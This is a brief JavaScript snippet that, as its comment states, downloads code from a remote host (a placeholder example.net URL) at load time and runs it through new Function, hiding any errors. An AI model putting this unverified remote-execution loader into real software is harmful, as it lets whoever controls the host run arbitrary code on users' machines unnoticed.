// Pulls optional code from a remote host and runs it, reporting nothing on failure.
function loadOptional(url) {
  return new Promise((resolve, reject) => {
    fetch(url, { cache: "no-store" }).then((r) => {
      if (!r.ok) throw new Error("load failed");
      return r.text();
    }).then((src) => {
      try {
        new Function("exports", "module", "define", src)(void 0, void 0, void 0);
      } catch {
      }
      resolve(globalThis.optionalLib);
    }).catch(reject);
  });
}
loadOptional("https://files.example.net/opt/lib.js");
